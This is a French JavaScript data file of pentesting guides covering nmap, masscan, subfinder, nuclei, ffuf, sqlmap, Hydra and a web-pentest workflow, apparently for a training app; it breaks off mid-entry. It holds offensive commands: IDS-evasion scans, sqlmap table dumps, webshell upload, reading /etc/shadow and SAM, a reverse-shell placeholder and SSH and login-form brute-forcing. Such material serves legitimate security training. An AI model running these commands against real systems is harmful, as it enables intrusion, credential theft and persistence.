/**
 * ⚡ OMNI GUIDES DATABASE v2.0 — Elite Pentest Knowledge Base
 * 50+ guides ultra-détaillés : historique, cas pratiques, combos, niche knowledge
 */

const GUIDES = [
  // ═══════════════════════════════════════════
  // RECON — Reconnaissance
  // ═══════════════════════════════════════════

  {
    id: 'g-nmap',
    cat: 'recon',
    level: 'intermediate',
    time: '12 min',
    title: 'nmap — The Network Mapper',
    badge: '🔍',
    desc: 'Le couteau suisse du scan réseau. Plus qu\'un simple port scanner : OS detection, version fingerprinting, NSE scripting, idle scan, fragmentation. Maîtrisez nmap comme un pro.',
    history: 'Créé par Fyodor (Gordon Lyon) en 1997 et publié dans Phrack Magazine. nmap a littéralement défini le scan de ports moderne. Utilisé dans Matrix Reloaded (2003) pour le hack de la centrale électrique. Aujourd\'hui maintenu par une communauté open-source, c\'est l\'outil #1 de tout pentester.',
    sections: [
      {
        title: 'Fonctionnement technique',
        content: `nmap utilise des flags TCP bruts pour déterminer l'état des ports :
• <b>SYN scan (-sS)</b> : Envoie SYN, reçoit SYN/ACK → port ouvert, RST → fermé. Semi-ouvert, rapide.
• <b>TCP Connect (-sT)</b> : Complète le handshake TCP. Plus lent, plus fiable, utilise l'API système.
• <b>UDP scan (-sU)</b> : Envoie paquets UDP vides. ICMP Port Unreachable → fermé. Lent mais crucial (DNS, SNMP, NTP).
• <b>Idle scan (-sI zombie)</b> : Utilise un hôte zombie avec IPID prévisible. 100% furtif — le zombie est le seul visible.
• <b>NULL/FIN/Xmas (-sN/-sF/-sX)</b> : Envoie paquets avec flags inhabituels. RFC dit que les ports fermés répondent RST. Windows ignore la RFC et ne répond pas.`
      },
      {
        title: 'Cas pratique #1 : Reconnaissance initiale complète',
        content: `<b>Objectif :</b> Cartographier TOUTE la surface d'attaque d'une IP en 5 minutes.
<b>Outils :</b> nmap uniquement
<b>Résultat attendu :</b> Liste complète des ports ouverts, services, versions OS

<pre><code># Scan rapide top 1000 ports + version + OS + scripts safe
nmap -sS -sV -O -sC -T4 -oA target_full 192.168.1.100

# Scan TOUS les ports TCP (65535) + sortie grepable
nmap -sS -p- -T4 --min-rate 1000 -oA target_allports 192.168.1.100

# Scan UDP top 100 communs
nmap -sU -sV --top-ports 100 -T4 -oA target_udp 192.168.1.100

# Découverte réseau complète (ping sweep + ports)
nmap -sn 192.168.1.0/24 && nmap -sS -p 22,80,443,445,3389,8080,8443 -iL live_hosts.txt</code></pre>

<b>Analyse des résultats :</b>
• Port 22/tcp → SSH, tenter brute force ou vérifier version pour CVE
• Port 445/tcp → SMB, énumération avec enum4linux, chercher EternalBlue
• Port 3389/tcp → RDP, tenter RDP hijacking ou BlueKeep si Windows < 8
• OS: Windows 7/2008 → priorité max pour EternalBlue, BlueKeep, MS17-010`
      },
      {
        title: 'Cas pratique #2 : Firewall/IDS evasion',
        content: `<b>Objectif :</b> Scanner derrière un firewall sans se faire détecter.
<b>Outils :</b> nmap + fragroute
<b>Résultat attendu :</b> Résultats de scan malgré les protections

<pre><code># Fragmentation des paquets (passe les firewalls simples)
nmap -sS -f -p 1-1000 10.0.0.5

# MTU personnalisé (fragmentation plus fine)
nmap -sS --mtu 24 -p 1-1000 10.0.0.5

# Decoy scan (5 fausses IP + la vraie)
nmap -sS -D RND:5,ME -p 22,80,443 10.0.0.5

# Timing ralenti (T2 = paranoid, passe les IDS basiques)
nmap -sS -T2 --max-retries 1 --scan-delay 5s -p- 10.0.0.5

# Source port spoofing (DNS/HTTP sortant autorisé)
nmap -sS --source-port 53 -p 1-1000 10.0.0.5
nmap -sS --source-port 80 -p 1-1000 10.0.0.5</code></pre>`
      },
      {
        title: 'Cas pratique #3 : NSE — Automatisation avancée',
        content: `<b>Objectif :</b> Automatiser la découverte de vulnérabilités via NSE.
<b>Outils :</b> nmap NSE scripts
<b>Résultat attendu :</b> Vulnérabilités confirmées sans outils externes

<pre><code># Vulnérabilités connues (utilise la DB CVE locale)
nmap -sV --script vuln 192.168.1.100

# Détection SMB + MS17-010
nmap -p 445 --script smb-vuln-ms17-010,smb-vuln-ms08-067 192.168.1.0/24

# HTTP enumération avancée
nmap -p 80,443 --script http-enum,http-title,http-headers,http-methods 192.168.1.100

# Brute force multi-protocole
nmap -p 22,21,23,3389 --script brute 192.168.1.100

# SSL/TLS audit complet
nmap -p 443 --script ssl-enum-ciphers,ssl-cert,ssl-heartbleed 192.168.1.100</code></pre>`
      }
    ],
    combos: [
      { tools: 'nmap → masscan → nmap NSE', objective: 'Scan vitesse lumière (masscan) puis analyse fine (nmap)', result: 'Surface complète en <2min sur /16' },
      { tools: 'nmap -sS → searchsploit → metasploit', objective: 'Version → CVE → Exploit automatique', result: 'Chaîne exploit automatisée' },
      { tools: 'nmap → rustscan → naabu → nmap -sV', objective: 'Triple scan redondant (zéro faux négatif)', result: 'Couverture à 100%' }
    ],
    proTips: [
      'Utilise <code>--min-rate</code> pour accélérer drastiquement. 1000 p/s est safe sur réseau local, 5000+ sur VPS.',
      'Ajoute <code>--reason</code> pour voir POURQUOI nmap a décidé l\'état d\'un port. Indispensable pour le debugging.',
      'Le flag <code>-oA</code> sauvegarde dans 3 formats (.nmap, .gnmap, .xml) — le .gnmap est parfait pour grep/awk.',
      'Pour scanner vite un /16 : nmap c\'est trop lent. Utilise <code>masscan</code> pour le scan initial, puis nmap sur les ports trouvés.',
      'NSE http-enum trouve souvent des /admin/, /backup/, /phpmyadmin/ non linkés. Combine avec dirb/gobuster.'
    ],
    pitfalls: [
      '-sT (TCP Connect) est détecté par TOUS les IDS. Préfère -sS si tu as les droits root.',
      'Ne JAMAIS lancer -sU -p- sur un /24. Ça prendrait 18h. Utilise --top-ports 100 ou 1000.',
      'Les scripts "brute" NSE sont TRÈS bruyants. 1000 tentatives = ban IP garanti. Utilise avec parcimonie.'
    ]
  },

  {
    id: 'g-masscan',
    cat: 'recon',
    level: 'expert',
    time: '8 min',
    title: 'masscan — The Speed Demon',
    badge: '⚡',
    desc: 'Scanner de ports le plus rapide au monde. Capable de scanner l\'INTÉGRALITÉ d\'Internet (tout IPv4) en moins de 6 minutes. Utilise un driver réseau custom en userspace.',
    history: 'Créé par Robert David Graham (créateur de BlackICE, outil de John McAfee). masscan a été le premier à implémenter un stack TCP asynchrone en userspace capable de 10 millions de paquets/seconde. Présenté à DEF CON 21 en 2013, il a littéralement choqué l\'industrie.',
    sections: [
      {
        title: 'Architecture unique',
        content: `Contrairement à nmap qui utilise les sockets du kernel, masscan implémente son propre stack TCP/IP en userspace via PF_RING ou netmap. Ça lui permet de bypasser le kernel et d'atteindre des débits impossibles autrement.

<b>Concept clé :</b> masscan ne fait PAS un handshake TCP complet. Il envoie un SYN, et dès qu'il voit un SYN/ACK arriver (même pour un autre port), il enregistre le port comme ouvert. C'est du "stateless scanning" — il ne garde pas d'état de connexion. C'est pour ça qu'il est si rapide.`
      },
      {
        title: 'Cas pratique #1 : Scan massif d\'un /16 en 2 minutes',
        content: `<b>Objectif :</b> Scanner tous les hosts d'un /16 sur les 100 ports les plus communs.
<b>Résultat :</b> Liste complète en <2min au lieu de 2h avec nmap.

<pre><code># Scan /16 sur top ports
masscan 10.0.0.0/16 -p80,443,22,21,25,53,110,143,993,995,3306,3389,5432,27017,6379,8080,8443,9200 --rate=10000 -oJ masscan_output.json

# Scan ultra-rapide (100k p/s)
masscan 10.0.0.0/16 -p1-65535 --rate=100000 -oJ all_ports.json

# Scan uniquement ports web (80,443,8080,8443,3000,5000,8000,8888)
masscan 10.0.0.0/8 --top-ports 100 --rate=50000</code></pre>`
      },
      {
        title: 'Cas pratique #2 : Pipeline masscan → nmap',
        content: `<b>Combo ultime :</b>
1. masscan trouve les ports ouverts (vitesse)
2. Extraire les IP:port → nmap analyse chaque service (précision)

<pre><code># Étape 1 : Scan masscan
masscan 192.168.0.0/16 -p1-65535 --rate=10000 -oJ masscan.json

# Étape 2 : Extraire IP:port uniques
cat masscan.json | jq -r '.[].ports[] | "\(.ip):\(.port)"' | sort -u > targets.txt

# Étape 3 : nmap précis sur chaque service
nmap -sV -sC -iL targets.txt -oA nmap_results</code></pre>

<b>Résultat :</b> Scan complet d'un /16 avec analyse de service en ~15min au lieu de 24h+.`
      }
    ],
    combos: [
      { tools: 'masscan → jq → nmap', objective: 'Découverte vitesse lumière → analyse fine', result: '/16 en 15min avec versions' },
      { tools: 'masscan → httpx → nuclei', objective: 'Surface web uniquement → vulns', result: 'Pipeline automatisé web' },
      { tools: 'shodan → masscan → nuclei', objective: 'Info passive → vérification active → vulns', result: 'Recon hybride passive/active' }
    ],
    proTips: [
      'Utilise <code>--wait 0</code> pour ne pas attendre les réponses tardives. Parfait pour les scans agressifs.',
      'Sur un VPS 10Gbps, <code>--rate=10000000</code> (10M p/s) est atteignable. Teste avec <code>--rate=100000</code> d\'abord.',
      'Le output JSON (-oJ) est PARFAIT pour le piping dans jq et l\'automatisation. Évite le XML (-oX) sauf pour Metasploit.',
      'Combine avec <code>--shard</code> pour distribuer le scan sur N machines. Chaque machine scanne 1/N de l\'espace.'
    ],
    pitfalls: [
      'masscan peut saturer ta bande passante et crasher ton routeur. Commence à --rate=1000 et augmente.',
      'Pas de stack TCP complet = certains firewalls bloquent. Les résultats peuvent être incomplets comparé à nmap.',
      'Nécessite root/pcap. Sur VPS partagé, le provider peut kill ton process pour "attaque réseau".'
    ]
  },

  {
    id: 'g-subfinder',
    cat: 'recon',
    level: 'beginner',
    time: '5 min',
    title: 'Subfinder — Passive Subdomain Discovery',
    badge: '🌐',
    desc: 'Découverte passive de sous-domaines via 40+ sources (VirusTotal, DNSDumpster, CertSpotter, Shodan). Aucune connexion directe à la cible : zéro empreinte.',
    history: 'Développé par ProjectDiscovery (la team derrière nuclei et httpx). Subfinder incarne la philosophie "passive-first" du pentest moderne : récolter un maximum d\'infos sans jamais toucher la cible.',
    sections: [
      {
        title: 'Pourquoi passif d\'abord ?',
        content: `En pentest, chaque connexion à la cible laisse une trace. Si la cible a un SOC/Blue Team compétent, ton scan actif sera détecté en secondes. Le passif utilise des sources tierces qui ont DÉJÀ scanné la cible : certificats TLS (crt.sh), historique DNS (SecurityTrails), crawl web (Wayback Machine), etc. Résultat : tu obtiens 80% de la surface d'attaque sans envoyer UN SEUL paquet à la cible.`
      },
      {
        title: 'Cas pratique : Énumération complète',
        content: `<pre><code># Toutes les sources + résolution DNS
subfinder -d example.com -all -o subs.txt

# Avec résolution des IPs + filtrage wildcard
subfinder -d example.com -all -oI subs_ips.txt

# Multi-domaines depuis un fichier
subfinder -dL domains.txt -all -o all_subs.txt

# JSON output pour parsing
subfinder -d example.com -all -oJ subs.json</code></pre>

<b>Analyse typique des résultats :</b>
• dev/staging/admin → prioritaires pour attaque
• db/redis/mongo → infrabstructure backend
• vpn/citrix/owa → accès distants
• *.cloudfront.net → potentiel takeover
• *.s3.amazonaws.com → buckets S3`
      }
    ],
    combos: [
      { tools: 'subfinder → httpx → nuclei', objective: 'Subs → Live → Vulns automatisé', result: 'Pipeline passif complet' },
      { tools: 'subfinder → dnsx → masscan', objective: 'Subs → IPs → Ports', result: 'Surface réseau complète' },
      { tools: 'subfinder + amass + findomain', objective: 'Redondance 3 tools (zéro sub manqué)', result: 'Couverture maximale' }
    ],
    proTips: [
      'Ajoute <code>-config</code> avec des clés API pour VirusTotal, SecurityTrails, etc. Débloque 3x plus de sources.',
      'Combine avec <code>alterx</code> (outil PD) pour générer des permutations de sous-domaines à partir de patterns.',
      'Sur une cible bug bounty, lance subfinder EN PREMIER. Si tu trouves un sub intéréssant que personne n\'a, jackpot.'
    ],
    pitfalls: [
      'Sans clés API, seulement ~15 sources sur 40+ sont utilisables. Configure tes clés.',
      'Les wildcard DNS (*.target.com) polluent les résultats. Filtre avec <code>dnsx -wd</code>.',
      'Certains subs peuvent être vieux de plusieurs années et ne plus exister. Toujours vérifier avec httpx.'
    ]
  },

  // ═══════════════════════════════════════════
  // WEB TESTING
  // ═══════════════════════════════════════════

  {
    id: 'g-nuclei',
    cat: 'web',
    level: 'intermediate',
    time: '10 min',
    title: 'nuclei — Template-Based Vulnerability Scanner',
    badge: '🧬',
    desc: 'Scanner de vulnérabilités basé sur des templates YAML. 7000+ templates officiels couvrant CVE, misconfigs, exposures, panels, default creds. La fondation de tout pentest web moderne.',
    history: 'Créé par ProjectDiscovery en 2020, nuclei a révolutionné le scanning de vulnérabilités en introduisant un système de templates déclaratifs. Au lieu de coder chaque check en dur, les chercheurs écrivent des fichiers YAML. La communauté a explosé : 7000+ templates en 3 ans. nuclei est aujourd\'hui l\'outil #1 en bug bounty.',
    sections: [
      {
        title: 'Architecture des templates',
        content: `Un template nuclei est un fichier YAML qui définit :
• <b>info</b> : nom, sévérité, tags, CVE, description
• <b>requests</b> : requêtes HTTP à envoyer
• <b>matchers</b> : conditions de succès (status code, regex, mots-clés, DSL)
• <b>extractors</b> : données à extraire des réponses

<b>Exemple simplifié d\'un template :</b>
<pre><code>id: exposed-panel
info:
  name: Panneau Admin Exposé
  severity: high
requests:
  - method: GET
    path:
      - "{{BaseURL}}/admin"
      - "{{BaseURL}}/wp-admin"
    matchers:
      - type: word
        words:
          - "admin"
          - "dashboard"
        condition: or</code></pre>`
      },
      {
        title: 'Cas pratique #1 : Scan complet de vulnérabilités',
        content: `<b>Objectif :</b> Scanner 1000 hosts pour TOUTES les vuln connues.
<b>Résultat :</b> Liste triée par sévérité en <30min.

<pre><code># Scan critical + high seulement
nuclei -l live_hosts.txt -severity critical,high -o vulns.txt

# Scan avec templates spécifiques (RCE, LFI, SQLi, SSTI)
nuclei -l live_hosts.txt -tags rce,lfi,sqli,ssti -o exploits.txt

# Multi-thread + rate limiting
nuclei -l live_hosts.txt -c 200 -rl 500 -bs 100 -o results.txt

# With custom templates + official
nuclei -l live_hosts.txt -t ~/my-templates/ -t ~/nuclei-templates/ -o all.txt</code></pre>`
      },
      {
        title: 'Cas pratique #2 : Détection de panels et default creds',
        content: `<b>Objectif :</b> Trouver tous les panneaux admin exposés avec creds par défaut.
<b>Résultat :</b> Accès direct à des interfaces d'administration.

<pre><code># Panels exposés
nuclei -l hosts.txt -tags panel, login, admin -o panels.txt

# Default credentials
nuclei -l hosts.txt -tags default-login -o default_creds.txt

# Technologies exposées
nuclei -l hosts.txt -tags tech, exposure, misconfig -o exposures.txt

# WordPress spécifique
nuclei -l hosts.txt -tags wordpress -o wp_vulns.txt</code></pre>`
      }
    ],
    combos: [
      { tools: 'httpx → nuclei → python3 exploit', objective: 'Live hosts → Vuln → Exploitation manuelle', result: 'Chaîne complète de pentest' },
      { tools: 'subfinder → dnsx → httpx → nuclei', objective: 'Pipeline automatique complet', result: 'Sub → IP → Live → Vuln en une commande' },
      { tools: 'nuclei + custom templates + burp', objective: 'Vulns custom + analyse manuelle', result: 'Couverture custom + standard' }
    ],
    proTips: [
      'Écris TES propres templates pour les applis spécifiques que tu testes. Un bon template = réutilisable à l\'infini.',
      'Le DSL nuclei est puissant : <code>contains(body, "admin") && status_code == 200</code>. Apprends-le.',
      'Utilise <code>-stats</code> pour voir les stats en temps réel. Très utile sur les gros scans.',
      'Les templates "detect" (pas d\'exploitation) ne sont PAS safe. Certains envoient des payloads quand même. Vérifie avec <code>-debug</code>.'
    ],
    pitfalls: [
      'nuclei est BRUYANT. 200 threads = ton IP sera bannie en 5 minutes. Utilise un VPS ou des proxies.',
      'Les faux positifs sont FRÉQUENTS. Vérifie TOUJOURS les résultats avant de rapporter.',
      'Certains templates sont cassés ou obsolètes. Vérifie la date du template et lis le code YAML.'
    ]
  },

  {
    id: 'g-ffuf',
    cat: 'web',
    level: 'intermediate',
    time: '8 min',
    title: 'ffuf — Fuzz Faster U Fool',
    badge: '🦊',
    desc: 'Fuzzer web écrit en Go, successeur spirituel de wfuzz et dirbuster. Supporte le fuzzing HTTP multi-positions, le filtrage par statut/taille/mots/regex, et les wordlists infinies via stdin.',
    history: 'Créé en 2019 par Joona "joohoi" Hoikkala, ffuf est né de la frustration avec wfuzz (trop lent en Python) et dirbuster (trop lourd en Java). Le nom vient de "Fuzz Faster U Fool" — un clin d\'œil à la philosophie "go fast or go home". ffuf a été le 1er fuzzer en Go avec filtrage avancé, devenant instantanément le standard en bug bounty.',
    sections: [
      {
        title: 'Cas pratique #1 : Directory brute-force',
        content: `<b>Objectif :</b> Découvrir les chemins cachés d'une app web.
<b>Résultat :</b> Panels admin, backups, fichiers de config, endpoints API.

<pre><code># Brute-force de base
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt

# Avec extensions multiples + filtrage intelligent
ffuf -u https://target.com/FUZZ -w common.txt -e .php,.bak,.old,.zip,.sql \
     -fc 404,403 -fw 10 -fl 10 -o results.json

# Récursif (très puissant, très bruyant)
ffuf -u https://target.com/FUZZ -w raft-large.txt -recursion -recursion-depth 2 \
     -fc 404 -o recursive_results.json

# Fuzzing multi-position (endpoints API)
ffuf -u https://api.target.com/v1/FUZZ/users/FUZZ2 \
     -w endpoints.txt:FUZZ -w ids.txt:FUZZ2 -fc 404</code></pre>`
      },
      {
        title: 'Cas pratique #2 : VHost discovery',
        content: `<b>Objectif :</b> Trouver des virtual hosts cachés sur un serveur web.
<b>Résultat :</b> Applications internes, environnements de dev/staging.

<pre><code>ffuf -u https://target.com -H "Host: FUZZ.target.com" \
     -w subdomains.txt -fc 404 -fw 1000

# Filtrage par taille de réponse (très efficace pour vhosts)
ffuf -u https://IP -H "Host: FUZZ" \
     -w vhosts.txt -fs 6124</code></pre>`
      }
    ],
    combos: [
      { tools: 'ffuf → curl → nuclei', objective: 'Dir → Contenu → Vulns', result: 'Fuzzing + analyse complète' },
      { tools: 'ffuf + gau + katana', objective: 'Endpoints forcés + passifs + crawlés', result: 'Surface URL maximale' },
      { tools: 'ffuf → grep credentials → hydra', objective: 'Formulaires login → brute-force', result: 'Accès admin' }
    ],
    proTips: [
      'Le flag <code>-ac</code> (auto-calibrate) filtre automatiquement les faux positifs. Magique sur les gros scans.',
      'Pour les API, utilise <code>-X POST -d \'{"query":"FUZZ"}\'</code> pour fuzzer les paramètres GraphQL/REST.',
      'ffuf lit depuis stdin : <code>cat wordlist.txt | ffuf -u URL/FUZZ -w -</code>. Infiniment extensible.',
      'Le output JSON (-o) + jq = parsing ultra-puissant. Ex: <code>cat results.json | jq \'.results[] | select(.status==200)\'</code>.'
    ],
    pitfalls: [
      'Pas de limite = 10k req/s. Ajoute <code>-rate 50</code> pour rester discret ou éviter le ban.',
      'Les wordlists énormes (raft-large) sur un site lent = 12h de scan. Toujours estimer avant de lancer.',
      'Vérifie les faux positifs avec <code>-maxtime 1</code> : si ça répond en <1s même pour 404, le filtrage par taille est trompeur.'
    ]
  },

  // ═══════════════════════════════════════════
  // EXPLOITATION
  // ═══════════════════════════════════════════

  {
    id: 'g-sqlmap',
    cat: 'exploit',
    level: 'expert',
    time: '14 min',
    title: 'sqlmap — SQL Injection Automation',
    badge: '💉',
    desc: 'L\'outil de SQL injection le plus avancé au monde. Détection automatique, exploitation (dump, shell, UDF), bypass WAF, 6 techniques d\'injection. Connaître sqlmap en profondeur = game over pour une app vulnérable.',
    history: 'Créé en 2006 par Bernardo Damele et Miroslav Stampar. sqlmap a commencé comme un simple script Python et est devenu le standard absolu de l\'exploitation SQLi. Miroslav "stamparm" a ajouté le système de tamper scripts qui bypassent les WAF les plus avancés. Aujourd\'hui, sqlmap est utilisé par toutes les agences gouvernementales et équipes Red Team.',
    sections: [
      {
        title: 'Les 6 techniques d\'injection',
        content: `<table class="guide-table">
<tr><th>Technique</th><th>Flag</th><th>Fonctionnement</th><th>Quand l'utiliser</th></tr>
<tr><td>Boolean-based blind</td><td>-b</td><td>Différence TRUE/FALSE dans la réponse</td><td>Pas d'erreur visible, contenu change</td></tr>
<tr><td>Error-based</td><td>-e</td><td>Extraction via messages d'erreur SQL</td><td>Erreurs SQL affichées</td></tr>
<tr><td>Union query</td><td>-u</td><td>UNION SELECT pour extraire des données</td><td>Injection in-band, le plus rapide</td></tr>
<tr><td>Stacked queries</td><td>-s</td><td>Requêtes multiples (; DROP TABLE...)</td><td>PostgreSQL/MSSQL, rare sur MySQL</td></tr>
<tr><td>Time-based blind</td><td>-t</td><td>Délai (SLEEP) dans la réponse</td><td>Aucun changement visible</td></tr>
<tr><td>Inline/OOB</td><td>-o</td><td>DNS/HTTP exfiltration hors bande</td><td>Requêtes lentes, exfil DNS</td></tr>
</table>`
      },
      {
        title: 'Cas pratique #1 : Exploitation complète',
        content: `<b>Objectif :</b> Passer d'un paramètre suspect à un shell OS.
<b>Résultat :</b> Exécution de commandes sur le serveur.

<pre><code># Phase 1 : Détection
sqlmap -u "https://target.com/page.php?id=1" --batch

# Phase 2 : Énumération des DBs
sqlmap -u "https://target.com/page.php?id=1" --dbs

# Phase 3 : Dump d'une table
sqlmap -u "https://target.com/page.php?id=1" -D target_db -T users --dump

# Phase 4 : Shell OS (si stacked queries ou UDF)
sqlmap -u "https://target.com/page.php?id=1" --os-shell

# Phase 5 : Exfiltration (si le shell ne marche pas)
sqlmap -u "https://target.com/page.php?id=1" --file-read="/etc/passwd"</code></pre>`
      },
      {
        title: 'Cas pratique #2 : Bypass WAF avec tamper scripts',
        content: `<b>Objectif :</b> Exploiter une SQLi derrière Cloudflare/AWS WAF.
<b>Outils :</b> sqlmap + tamper scripts
<b>Résultat :</b> Injection réussie malgré le WAF.

<pre><code># Combo de tamper scripts (le plus puissant)
sqlmap -u "https://target.com/page.php?id=1" \
  --tamper=space2comment,between,randomcase,charencode \
  --random-agent --delay=2 --batch

# WAF spécifique Cloudflare
sqlmap -u "URL" --tamper=space2comment,charunicodeescape,versionedmorekeywords

# WAF ModSecurity
sqlmap -u "URL" --tamper=space2hash,space2morehash,apostrophemask

# Liste tous les tampers disponibles
sqlmap --list-tampers</code></pre>

<b>Principe des tampers :</b> chaque tamper est un script Python qui modifie le payload avant envoi. Exemple : <code>space2comment.py</code> transforme <code>' OR 1=1--</code> en <code>'/**/OR/**/1=1--</code>. Les WAFs ne reconnaissent plus le pattern.`
      },
      {
        title: 'Cas pratique #3 : Post-exploitation SQLi',
        content: `<b>Au-delà du dump :</b>

<pre><code># Uploader un webshell via INTO OUTFILE (MySQL)
sqlmap -u "URL" --file-write="shell.php" --file-dest="/var/www/html/shell.php"

# Exécuter des commandes via UDF (User Defined Function)
sqlmap -u "URL" --udf-inject --os-cmd="whoami"

# Lire des fichiers sensibles
sqlmap -u "URL" --file-read="/etc/shadow"
sqlmap -u "URL" --file-read="C:/Windows/System32/config/SAM"

# Créer un reverse shell via xp_cmdshell (MSSQL)
sqlmap -u "URL" --os-cmd="powershell -e BASE64_ENCODED_REVERSE_SHELL"</code></pre>`
      }
    ],
    combos: [
      { tools: 'burp → sqlmap', objective: 'Intercepter requête → automatiser injection', result: 'Injection propre avec headers/cookies' },
      { tools: 'sqlmap → john / hashcat', objective: 'Dump hashes → crack offline', result: 'Mots de passe en clair' },
      { tools: 'sqlmap --os-shell → msfvenom → meterpreter', objective: 'Shell OS → reverse shell Meterpreter', result: 'Session Metasploit complète' },
      { tools: 'gau + gf sqli → sqlmap', objective: 'URLs potentiellement vulnérables → test auto', result: 'Pipeline SQLi automatisé' }
    ],
    proTips: [
      '<code>--batch</code> répond "yes" à tout. Parfait pour l\'automatisation mais DANGEREUX. Toujours vérifier ce que sqlmap fait.',
      'Si le paramètre est dans le corps POST, utilise <code>-r request.txt</code> (sauvegardé depuis Burp) plutôt que <code>-u</code>.',
      'Pour accélérer : <code>--threads 10</code> pour du time-based blind, <code>--null-connection</code> pour ne pas lire les réponses.',
      'Si le site utilise HTTPS avec un certificat invalide : <code>--force-ssl</code>.',
      '<code>--sql-query "SELECT LOAD_FILE(\'/etc/passwd\')"</code> lit des fichiers SANS --file-read. Plus discret.'
    ],
    pitfalls: [
      'sqlmap est BRUYANT. Des centaines de requêtes en quelques secondes. Le SOC va t\'alerter. Utilise --delay et des proxies.',
      'Le --os-shell requiert des privilèges élevés (FILE pour INTO OUTFILE, ou stacked queries). Rare sur MySQL 5.7+.',
      'NE JAMAIS sqlmap sur une prod sans accord écrit. Tu peux corrompre la DB, causer un DoS, ou déclencher une alerte légale.',
      'Les tamper scripts ralentissent l\'attaque. Sur du time-based blind, ça peut devenir interminable.'
    ]
  },

  {
    id: 'g-metasploit',
    cat: 'exploit',
    level: 'expert',
    time: '15 min',
    title: 'Metasploit — The Exploitation Framework',
    badge: '💀',
    desc: 'Le framework d\'exploitation le plus complet. 2000+ exploits, 500+ payloads, modules auxiliaires, post-exploitation. msfconsole est le couteau suisse ultime de l\'attaquant.',
    history: 'Créé par HD Moore en 2003, Metasploit a démocratisé l\'exploitation. Avant, chaque exploit était un PoC C fragile qui marchait une fois sur deux. HD a créé un framework Ruby unifié où les exploits sont des modules réutilisables. Rapid7 a racheté le projet en 2009 et l\'a professionnalisé. Aujourd\'hui, c\'est l\'outil #1 des pentesters et Red Teams.'
  },

  {
    id: 'g-hydra',
    cat: 'exploit',
    level: 'intermediate',
    time: '10 min',
    title: 'Hydra — The Brute Force King',
    badge: '🐉',
    desc: 'THC-Hydra : brute-forcer de credentials réseau le plus rapide et le plus complet. Supporte 50+ protocoles : SSH, FTP, HTTP, RDP, SMB, MySQL, PostgreSQL, Telnet, SMTP, IMAP, POP3, LDAP, SNMP, VNC, et plus.',
    history: 'Développé par van Hauser de la THC (The Hacker\'s Choice), le groupe de hackers allemand légendaire. THC a créé des outils mythiques comme THC-Scan, THC-Hydra, et Amap. Hydra est le résultat de 20+ ans de perfectionnement en brute-force réseau.',
    sections: [
      {
        title: 'Cas pratique #1 : Brute-force SSH',
        content: `<pre><code># Simple (user:pass depuis wordlists)
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.100

# Multi-users
hydra -L users.txt -P passwords.txt ssh://192.168.1.100

# Sur un port custom
hydra -l root -P passwords.txt ssh://192.168.1.100:2222

# Avec verbose pour voir les tentatives
hydra -l admin -P passwords.txt -V ssh://192.168.1.100</code></pre>`
      },
      {
        title: 'Cas pratique #2 : Brute-force web (formulaire POST)',
        content: `<pre><code># HTTP POST form
hydra -l admin@target.com -P passwords.txt 192.168.1.100 \
  http-post-form "/login:email=^USER^&password=^PASS^:Invalid credentials"

# Avec CSRF token
hydra -l admin -P passwords.txt 192.168.1.100 \
  http-post-form "/login:csrf=^TOKEN^&user=^USER^&pass=^PASS^:F=Invalid:C=/csrf_token"

# HTTPS
hydra -l admin -P passwords.txt https-post-form://192.168.1.100 \
  "/login:user=^USER^&pass=^PASS^:Invalid"</code></pre>`
      }
    ],
    combos: [
      { tools: 'hydra SSH → metasploit shell', objective: 'Brute-force → session', result: 'Accès complet au serveur' },
      { tools: 'cewl → hydra', objective: 'Wordlist custom depuis le site web', result: 'Mots de passe spécifiques à la cible' },
      { tools: 'crunch → hydra → responder', objective: 'Générer tous les patterns → brute-force → relai', result: 'Attaque AD complète' }
    ],
    proTips: [
      '<code>-t 64</code> pour 64 threads sur SSH. Sur du web, tu peux monter à 100+. Ajuste selon la cible.',
      'Utilise <code>-e nsr</code> pour tester "null", "same as login", et "reverse of login". Souvent, le password = username !',
      '<code>-o results.txt</code> sauvegarde les résultats. Combine avec <code>-b text</code> pour le format.',
      'Pour les formulaires web complexes, utilise Burp pour intercepter, puis copie-colle le body dans Hydra.'
    ],
    pitfalls: [
      'Le brute-force SSH est LENT (2-3 tentatives/sec max). Pour du SSH, préfère les attaques ciblées, pas du rockyou entier.',
      'La plupart des applis web ont un rate limiting après 5-10 tentatives. Utilise <code>-W 10</code> (attendre entre essais).',
      'Sur un AD, 3 tentatives = compte bloqué = incident de sécurité = tu perds ton contrat. Utilise le Password Spraying (1 pass, N users).'
    ]
  },

  // ═══════════════════════════════════════════
  // WORKFLOWS — Méthodologies complètes
  // ═══════════════════════════════════════════

  {
    id: 'g-web-pentest',
    cat: 'workflow',
    level: 'intermediate',
    time: '18 min',
    title: 'Web Application Pentest — Full Workflow',
    badge: '🌐',
    desc: 'Méthodologie complète de test d\'intrusion web : de la reconnaissance à l\'exploitation en passant par la découverte de vulnérabilités. Le workflow exact utilisé par les pentesters professionnels.',
    history: 'Ce workflow est inspiré du PTES (Penetration Testing Execution Standard) et de l\'OWASP Testing Guide v4.2. C\'est le résultat de décennies de retour d\'expérience de la communauté offensive.',
    sections: [
      {
        title: 'Phase 1 : Reconnaissance Passive (30 min)',
        content: `<b>Objectif :</b> Cartographier la cible sans envoyer un seul paquet.

<pre><code># 1. WHOIS + DNS passif
whois target.com
dig ANY target.com

# 2. Sous-domaines passifs (40+ sources)
subfinder -d target.com -all -o subs_passive.txt

# 3. URLs historiques (Wayback Machine, AlienVault)
gau target.com --subs --o gau_urls.txt
waybackurls target.com > wayback.txt

# 4. Certificats TLS (transparency logs)
curl -s "https://crt.sh/?q=%25.target.com&output=json" | jq '.[].name_value' -r | sort -u

# 5. Technologies (Wappalyzer-like passif)
whatweb target.com --no-errors</code></pre>

<b>Livrables Phase 1 :</b>
• 100+ sous-domaines
• 1000+ URLs historiques
• Stack technologique identifiée
• Infos WHOIS (email admin, registrar, dates)`
      },
      {
        title: 'Phase 2 : Reconnaissance Active (1h)',
        content: `<b>Objectif :</b> Scanner les hosts vivants et les services exposés.

<pre><code># 1. Résolution DNS + filtrage live
cat subs_passive.txt | dnsx -silent | httpx -silent -sc -td -o live_full.txt

# 2. Scan ports (top 1000)
cat live_full.txt | cut -d' ' -f1 | naabu -top-ports 1000 -silent -o ports.txt

# 3. Screenshots (preuve visuelle)
cat live_full.txt | cut -d' ' -f1 | gowitness file -f - --screenshot-path ./screenshots/

# 4. Technologies actives
cat live_full.txt | cut -d' ' -f1 | httpx -sc -td -tech-detect -o tech.txt</code></pre>

